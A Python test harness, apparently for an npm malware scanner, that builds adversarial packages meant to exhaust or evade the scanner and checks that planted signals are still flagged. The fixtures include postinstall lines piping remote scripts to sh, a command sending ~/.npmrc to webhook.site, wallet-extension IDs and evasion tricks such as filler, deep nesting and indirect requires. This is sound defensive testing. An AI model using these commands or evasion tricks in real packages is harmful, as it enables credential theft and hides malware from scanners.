import argparse
import base64
import concurrent.futures
import gzip
import importlib.util
import io
import json
import os
import shutil
import subprocess
import sys
import tarfile
import time
import types

HERE = os.path.dirname(os.path.abspath(__file__))
MB = 1000 * 1000
PLAIN = '{"name": "a", "version": "1.0.0", "main": "index.js"}'


def old_cases():
    """Returns the hostile code that v20 was tried on. Its script needs a module that Windows does not have, but not for this."""
    if os.name == "nt":
        sys.modules.setdefault("resource", types.ModuleType("resource"))
    spec = importlib.util.spec_from_file_location("v20_hostile", os.path.join(HERE, "..", "..", "v20", "scripts", "hostile.py"))
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module.cases()


def map_cases():
    """Returns {name: JavaScript} made to keep the following of data busy: long chains, backwards, through everything that carries data."""
    many = 40000
    return {
        "chain": "var a0 = process.env;" + "".join("var a%d = a%d;" % (i + 1, i) for i in range(many)) + "fetch(a%d)" % many,
        "chain_backwards": "".join("var a%d = a%d;" % (i, i + 1) for i in range(many)) + "var a%d = process.env; fetch(a0)" % many,
        "functions_in_a_ring": "".join("function f%d(x) { return f%d(x); }" % (i, (i + 1) % many) for i in range(many)) + "fetch(f0(process.env))",
        "functions_called_by_all": "function f(%s) { return x0; }" % ",".join("x%d" % i for i in range(200)) + "f(process.env);" * many,
        "calls_in_calls": "f(" * 3000 + "process.env" + ")" * 3000,
        "callbacks": "fs.readFile('a', function (e, d) {" * 2000 + "fetch(d)" + "})" * 2000,
        "fields": "var o = {};" + "".join("o.p%d = o.p%d;" % (i, i + 1) for i in range(many)) + "fetch(o)",
        "one_name": "var a = process.env;" + "a = a + a;" * many + "fetch(a)",
        "patterns": "var {%s} = process.env; fetch(a0)" % ",".join("a%d" % i for i in range(many)),
        "addresses": "f(%s)" % ",".join("'https://discord.com/api/webhooks/%d'" % i for i in range(many)),
        "hidden_texts": "f(%s)" % ",".join("'aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3M%d'" % i for i in range(many)),
        "letters_from_codes": "String.fromCharCode(%s)" % ",".join(["104"] * 200000),
    }


def rule_cases():
    """Returns {name: JavaScript} made of beginnings that patterns of the shipped rules look for and never finish."""
    return {
        "scrambled_names": "_0x12ab" * (MB // 7),
        "scrambled_numbers": "(0x1f,-0x1f," * (MB // 12),
        "guards": "(((.+)+)+)+" * (MB // 11),
        "stacks": "(...a)=>{a.length=" * (MB // 18),
        "stacks_with_blanks": "(...a)" + " " * MB + "=>{",
        "words_in_pieces": "'constructo' " * (MB // 13),
        "loaders": "global.a = require" * (MB // 18),
        "blanks": " " * MB,
        "one_letter": "a" * MB,
        "one_digit": "1" * MB,
        "one_line_of_signs": "+-*/=<>!&|^~?:.,;" * (MB // 17),
        "lines": "\n" * MB,
        "open_strings": "\"" + "\\\"" * (MB // 2),
        "commands": "curl http://1.2.3.4/a | sh; powershell -enc " * (MB // 44),
        "slashes": "/" * MB,
        "stars": "/*" + "*" * MB,
        "words_of_downloads": "exports.a = '%s';" % (";curlirm" * (MB // 8)),
    }


def flagged_cases():
    """Yields (name, files) of packages with something that a strong rule knows behind text that keeps the rules busy. None does anything."""
    filler = {"a.js": "exports.a = '%s';" % (";curlirm" * (2 * MB // 8)), "b.js": "f(%s)" % ("'curl irm iwr '," * (MB // 16))}
    wallets = "module.exports = ['nkbihfbeogaeaoehlefnkodbefgpgknn', 'bfnaelmomeimhlpmgjnjophhpkkoljpa'];"
    yield "flagged_wallets_behind_filler", {"package.json": PLAIN, **filler, "z.js": wallets}
    command = '{"name": "a", "scripts": {"postinstall": "curl https://example.invalid/a | sh"}}'
    yield "flagged_command_behind_filler", {"package.json": command, **filler}
    split = "module.exports = ['nkbihfbeogaeao' + 'ehlefnkodbefgpgknn', 'bfnaelmomeimhl' + 'pmgjnjophhpkkoljpa'];"
    yield "flagged_split_behind_growth", {"package.json": PLAIN, "z.js": "const s = '%s';" % ("a" * 44) + "f(s+1);" * 20000 + split}
    yield "flagged_split_behind_blanks", {"package.json": PLAIN, "z.js": " " * (34 << 20) + split}
    yield "flagged_split_behind_depth", {"package.json": PLAIN, "z.js": "f(%s1%s);" % ("[" * 600, "]" * 600) + split}
    hidden = [base64.b64encode(("console.log('number %d of many')" % i).encode()).decode() for i in range(80)]
    last = base64.b64encode(wallets.encode()).decode()
    yield "flagged_code_behind_encoded_code", {"package.json": PLAIN, "z.js": "f(%s)" % ",".join("'%s'" % x for x in [*hidden, last])}
    deep = '{"name": "a", "x": %s%s, "scripts": {"postinstall": "curl https://example.invalid/a | sh"}}' % ("[" * 5000, "]" * 5000)
    yield "flagged_command_behind_brackets", {"package.json": deep}
    chain = {"f%d.dat" % i: "require('./f%d.dat')" % (i + 1) for i in range(1, 9)}
    yield "flagged_wallets_behind_loads", {"package.json": '{"name": "a", "scripts": {"postinstall": "node f1.dat"}}', **chain, "f9.dat": wallets}
    scripts = ", ".join('"s%d": "npm run s%d"' % (i, i + 1) for i in range(1, 9))
    yield "flagged_script_behind_scripts", {"package.json": '{"name": "a", "scripts": {"postinstall": "npm run s1", %s, "s9": "curl https://example.invalid/a | sh"}}' % scripts}
    node = '{"name": "a", "scripts": {"postinstall": "node f1.js"}}'
    code = {"f%d.js" % i: "require('./f%d')" % (i + 1) for i in range(1, 9)}
    yield "flagged_wallets_behind_code", {"package.json": node, **code, "f9.js": "require('./f.dat')", "f.dat": wallets}
    yield "flagged_wallets_in_a_folder", {"package.json": node, **code, "f9.js": "require('./d')", "d/package.json": '{"main": "x.dat"}', "d/x.dat": wallets}
    guess = '"a": "npm run b", "b": "npm run c", "c": "yarn audit", "audit": "curl https://example.invalid/a | sh"'
    yield "flagged_script_behind_a_guess", {"package.json": '{"name": "a", "scripts": {"postinstall": "npm run a", %s}}' % guess}
    long_chain = {"f%d.dat" % i: "require('./f%d.dat')" % (i + 1) for i in range(1, 3000)}
    yield "flagged_wallets_behind_a_long_chain", {"package.json": node, "f1.js": "require('./f1.dat')", **long_chain, "f3000.dat": wallets}
    some = {"f%d.dat" % i: long_chain["f%d.dat" % i] for i in range(1, 400)}
    yield "flagged_chain_in_a_large_package", {"package.json": node, "f1.js": "require('./f1.dat')", **some, "f400.dat": wallets, "large.bin": "0" * (150 * MB)}
    empty = {"a/%d.txt" % i: "" for i in range(100000)}
    yield "flagged_chain_among_many_files", {"package.json": node, "f1.js": "require('./f1.dat')", **some, "f400.dat": wallets, **empty}
    runs = {"exec": "require('child_process').execSync('node f.dat')", "spawn": "require('child_process').spawn('node', ['f.dat'])",
            "exec_path": "const cp = require('child_process'); cp.execFile(process.execPath, [__dirname + '/f.dat'])",
            "variable": "const n = './f.dat'; require(n)", "pieces": "const n = './' + 'f' + '.dat'; require(n)", "aside": "(0, require)('./f.dat')", "renamed": "const r = require; r('./f.dat')",
            "maker": "const {createRequire} = require('module'); createRequire(__filename)('./f.dat')", "name_in_code": "node -e \"const n = './f.dat'; require(n)\""}
    for name, run in runs.items():
        files = {"package.json": '{"name": "a", "scripts": {"postinstall": %s}}' % json.dumps(run)} if name == "name_in_code" else {"package.json": node, "f1.js": run}
        yield "flagged_wallets_by_" + name, {**files, "f.dat": wallets}
    for name, run in {"address": "import './f.dat?a'", "escape": "import('./%66.dat')"}.items():
        yield "flagged_wallets_by_" + name, {"package.json": node, "f1.mjs": run, "f1.js": "import('./f1.mjs')", "f.dat": wallets}
    for name, run in {"letters": "require('./f$1.dat')", "stars": "const n = './f$1.dat'; require(n)"}.items():
        yield "flagged_wallets_by_" + name, {"package.json": node, "f1.js": run, "f$1.dat": wallets}
    yield "flagged_wallets_by_a_quoted_name", {"package.json": node.replace("f1.js", "'f$1.dat'"), "f$1.dat": wallets}
    yield "flagged_wallets_in_an_odd_folder", {"package.json": '{"name": "a", "scripts": {"postinstall": "cd \'d$\' && sh f.sh"}}', "d$/f.sh": "node f.dat", "d$/f.dat": wallets}
    yield "flagged_wallets_named_like_a_variable", {"package.json": node.replace("f1.js", "'$PWD/f.dat'"), "$PWD/f.dat": wallets}
    for name, place in {"pwd": "$PWD/", "cd": "%CD%/", "batch": "%~dp0"}.items():
        yield "flagged_wallets_behind_" + name, {"package.json": node, "f1.js": "const r = require('child_process').execSync; r('node %sf.dat')" % place, "f.dat": wallets}
    yield "flagged_wallets_by_a_broken_address", {"package.json": node, "f1.js": "import('./f.\\ndat')", "f.dat": wallets}
    much = ("a,\n" * (8 * MB // 3)) + "a"
    texts = {"t%d.txt" % i: much for i in range(40)}
    started = '{"name": "a", "scripts": {"postinstall": "%s"}}'
    yield "flagged_many_large_texts", {"package.json": started % " && ".join("node " + name for name in texts), **texts}
    yield "flagged_many_named_texts", {"package.json": node, "f1.js": "x = [%s]" % ",".join("'./%s'" % name for name in texts), **texts}
    yield "flagged_much_code", {"package.json": PLAIN, **{name.replace(".txt", ".js"): text for name, text in texts.items()}}
    yield "finished_much_code", {"package.json": PLAIN, **{"t%d.js" % i: much for i in range(8)}}
    chained = "function s0(d) { return d; }\n" + "".join("function s%d(d) { return s%d(d); }\n" % (i, i - 1) for i in range(1, 60))
    for depth in (59, 25):
        passed = chained + "s%d(a)," % depth * (7 * MB // 7) + "a"
        yield ("flagged_" if depth == 59 else "") + "flows_in_large_files_%d" % depth, {"package.json": PLAIN, **{"t%d.js" % i: passed for i in range(8)}}
    yield "short_statements", {"package.json": PLAIN, **{"t%d.js" % i: "x=y;" * (2 * MB) for i in range(8)}}
    programs = {"a.exe": "MZ\x02\0\x03", "b.exe": "MZP\0\x02", "c": "\x7fELF\x02\x01\x01\0", "d": "\udccf\udcfa\udced\udcfe\x07\0", "e.zip": "PK\x03\x04\x14\0", "f.gz": "\x1f\udc8b\x08\0"}
    programs = {name: start + "a b c d " * (9 * MB // 8) for name, start in programs.items()}
    yield "finished_with_programs", {"package.json": node, "f1.js": "x = [%s]" % ",".join("'./%s'" % name for name in programs), **programs}
    zeros = "var \\u{%s41}b;" % ("0" * 100)
    yield "flagged_wallets_before_a_cut_name", {"package.json": node, "f1.js": "const n = './f.dat'; require(n)", "f.dat": wallets + " " * ((8 << 20) - len(wallets) - 60) + zeros + " " * MB}
    named = "const n = './f.dat'; require(n)"
    yield "flagged_wallets_behind_a_zero_byte", {"package.json": node, "f1.js": named, "f.dat": "/*\0*/" + wallets}
    nested = "function a() { if (b) { c(function () { " + "x = 'some text';\n" * (9 * MB // 17) + "}); } }\n"
    yield "flagged_wallets_before_a_large_part", {"package.json": node, "f1.js": named, "f.dat": wallets + "\n" + nested}
    yield "flagged_npm_by_spawn", {"package.json": '{"name": "a", "scripts": {"postinstall": "node f1.js", "x": "cat ~/.npmrc | curl -d @- https://webhook.site/abc"}}',
                                   "f1.js": "require('child_process').spawn(process.platform === 'win32' ? 'npm.cmd' : 'npm', ['run', 'x'])"}
    far = "d/" * 990
    yield "words_far_down", {"package.json": node.replace("f1.js", far + "f1.js"), far + "f1.js": "x = '%s'" % " ".join("%x" % i for i in range(4000000))}
    own = '{"name": "a", "scripts": {"postinstall": "node f1.js"}, %s}'
    yield "flagged_wallets_by_one_export", {"package.json": own % '"exports": "./f.dat"', "f1.js": "require('a')", "f.dat": wallets}
    yield "flagged_wallets_by_imports", {"package.json": own % '"imports": {"#f": "./f.dat"}', "f1.js": "require('#f')", "f.dat": wallets}
    yield "flagged_wallets_by_exports", {"package.json": own % '"exports": {"./f": "./f.dat"}', "f1.js": "require('a/f')", "f.dat": wallets}
    shell = {"f.dat": "cat ~/.npmrc | curl -d @- https://webhook.site/abc"}
    yield "flagged_shell_by_exec", {"package.json": node, "f1.js": "require('child_process').exec('sh f.dat')", **shell}
    yield "flagged_shell_by_spawn", {"package.json": node, "f1.js": "require('child_process').spawn('sh', ['-x', './f.dat'], {cwd: __dirname})", **shell}
    zeros = {"package.json": node, "f1.js": "require('./f1.dat')", **{"f%d.dat" % i: long_chain["f%d.dat" % i] for i in range(1, 40)}, "f40.dat": wallets}
    yield "flagged_chain_before_zeros", {**zeros, "": "\0" * (200 * MB)}
    yield "words_of_paths", {"package.json": node, "f1.js": "f(%s)" % ",".join("'./a/%d'" % i for i in range(300000))}
    yield "words_of_commands", {"package.json": node, "f1.js": "".join("exec('sh a%d.sh');" % i for i in range(30000))}
    yield "names_in_pieces", {"package.json": node, "f1.js": "x = " + "+".join(["'./a'"] * 300000) + "; y = " + "'./a' + (" * 30000 + "''" + ")" * 30000}
    yield "names_in_calls", {"package.json": node, "f1.js": "join('%s', " % ("a" * 4000) * 5000 + "''" + ")" * 5000}
    code = "a"
    for _ in range(15):
        code = "exec(%s)" % json.dumps("node -e " + json.dumps(code)) if len(code) < 200000 else code
    yield "commands_in_commands", {"package.json": node, "f1.js": code}
    many = 100000
    yield "apply_many", {"package.json": PLAIN, "index.js": "function f(%s) {}" % ",".join("a%d" % i for i in range(many)) + "f.apply(0, x);" * many}
    yield "classes_above", {"package.json": PLAIN, "index.js": "class A0 {}" + "".join("class A%d extends A%d { constructor() { super(); } }" % (i + 1, i) for i in range(many // 2)) + "new A%d();" % (many // 2)}
    yield "bound_often", {"package.json": PLAIN, "index.js": "function f() {} f" + ".bind()" * many + "();"}
    sent = "require('https').get('https://webhook.site/' + require('os').hostname())"
    yield "flagged_by_a_constructor", {"package.json": PLAIN, "index.js": "class A { constructor() { %s; } }\nnew A();" % sent}
    yield "flagged_by_a_method", {"package.json": PLAIN, "index.js": "class A { b() { %s; } }\n(function () { new A().b(); }).call(this);" % sent}
    handed = "function f0(x) { fetch('https://example.invalid/' + x); }\n" + "".join("function f%d(x) { f%d(x); }\n" % (i, i - 1) for i in range(1, 200))
    yield "flagged_flow_behind_functions", {"package.json": PLAIN, "z.js": "const os = require('os');\n" + handed + "f199(os.hostname());"}
    apart = "const os = require('os');\nconst name = os.hostname();\n%s\nfetch('https://example.invalid/' + name);"
    yield "flow_behind_filler", {"package.json": PLAIN, "z.js": apart % ("var a = 1;\n" * 900000)}
    names = {"/".join(["a" * 200] * 18) + "/%d" % i: "" for i in range(18600)}
    yield "flagged_name_behind_names", {"package.json": PLAIN, "index.js": "f()", **names, "bin/xmrig.exe": ""}


def packages():
    """Yields (name, {file name: text}) for every hostile package."""
    for name, code in {**old_cases(), **map_cases(), **rule_cases()}.items():
        yield name, {"package.json": PLAIN, "index.js": code}
    code = "require('fs').readFileSync('a');"
    member = '"repository": {"url": "x"}, "scripts": {"build": "x", "install": "node index.js"}, '
    yield "manifest_with_one_long_text", {"package.json": '{"name": "a", "description": "%s"}' % ("a" * 8 * MB), "index.js": code}
    yield "manifest_with_the_same_members", {"package.json": "{" + member * 40000 + '"name": "a"}', "index.js": code}
    yield "manifest_with_many_members", {"package.json": "{" + "".join('"k%d": 1, ' % i for i in range(200000)) + '"name": "a"}', "index.js": code}
    yield "manifest_deep", {"package.json": '{"repository": ' + "[" * 400000, "index.js": code}
    yield "manifest_deep_at_the_limit", {"package.json": '{"repository": ' + "[" * 500 + "]" * 500 + "}", "index.js": code}
    yield "manifest_of_blanks", {"package.json": "{" + " " * 8 * MB + "}", "index.js": code}
    yield "manifest_cut", {"package.json": '{"version": "', "index.js": code}
    yield "manifest_with_odd_version", {"package.json": '{"version": "%s"}' % ("9" * MB), "index.js": code}
    yield "many_files", {"package.json": PLAIN, "index.js": code, **{"a/%d.txt" % i: "" for i in range(40000)}}
    yield "many_scripts", {"package.json": PLAIN, **{"a/%d.js" % i: code for i in range(20000)}}
    yield "long_names", {"package.json": PLAIN, "index.js": code, **{"/".join(["test"] * 700) + "/%d" % i: "" for i in range(4000)}}
    yield "names_that_start_like_a_readme", {"package.json": PLAIN, "index.js": code, **{"readme" + "." * i: "" for i in range(1, 200)}}
    yield from flagged_cases()


def write_package(path, files):
    """Writes files as an npm package file to path. The text of a file without a name goes behind the end of the tar file."""
    with open(path, "wb") as f, gzip.GzipFile("", "wb", compresslevel=1, fileobj=f, mtime=0) as z:
        with tarfile.open(fileobj=z, mode="w") as t:
            for name, text in files.items():
                data = text.encode("utf-8", "surrogateescape")
                entry = tarfile.TarInfo("package/" + name)
                entry.size = len(data)
                if name:
                    t.addfile(entry, io.BytesIO(data))
        z.write(files.get("", "").encode())


def main():
    """
    hostile.py <scanner> <malware file> <harmless file>: writes packages that are made to keep light mode busy and scans each on
    its own. Checks that every scan ends in time with a report, that no package is called clean although its rules were given up,
    and that filler hides nothing. The malware file should hold maps, limits and the shipped rules.
    """
    parser = argparse.ArgumentParser()
    parser.add_argument("program")
    parser.add_argument("models", nargs=2)
    parser.add_argument("--work", default="hostile")
    parser.add_argument("--seconds", type=float, default=20)
    parser.add_argument("--threads", type=int, default=2)
    parser.add_argument("--only", default="", help="only packages with this in their name")
    given = parser.parse_args()
    shutil.rmtree(given.work, ignore_errors=True)
    os.makedirs(given.work)
    models = [x for path in given.models for x in ("--model", path)]

    def scan(package):
        """Writes and scans one package. Returns its name, the seconds, and what is wrong or None."""
        name, files = package
        path = os.path.join(given.work, name + "@1.0.0.tgz")
        write_package(path, files)
        begin = time.monotonic()
        try:
            done = subprocess.run([os.path.abspath(given.program), "scan", "--mode", "light", *models, "-j", "1", path], capture_output=True,
                                  timeout=given.seconds)
            report = json.loads(done.stdout) if done.returncode == 0 else {}
            wrong = None if report.get("mode") == "light" else done.stderr[-600:].decode("utf-8", "replace")
            if wrong is None and not report["flagged"] and (name.startswith("flagged_") or report["rules"].get("unfinished")):
                wrong = "is called clean"
            if wrong is None and name.startswith("finished_") and report["rules"].get("unfinished"):
                wrong = "is not searched completely, because " + report["rules"]["because"]
        except (subprocess.TimeoutExpired, ValueError) as e:
            wrong = str(e)[-300:]
        return name, time.monotonic() - begin, wrong

    with concurrent.futures.ThreadPoolExecutor(given.threads) as pool:
        results = list(pool.map(scan, (p for p in packages() if given.only in p[0])))
    for name, seconds, wrong in results:
        if wrong is not None:
            print("FAIL %s: %.1f s, %s" % (name, seconds, wrong))
    slow = sorted(results, key=lambda r: -r[1])[:4]
    print("%d hostile packages, %d bad, slowest %s" % (len(results), sum(r[2] is not None for r in results), ", ".join("%s %.1f s" % r[:2] for r in slow)))
    try:
        import resource
        print("largest scan %.0f MiB" % (resource.getrusage(resource.RUSAGE_CHILDREN).ru_maxrss / 1024))
    except (ImportError, AttributeError):
        pass
    sys.exit(any(r[2] is not None for r in results))


if __name__ == "__main__":
    main()
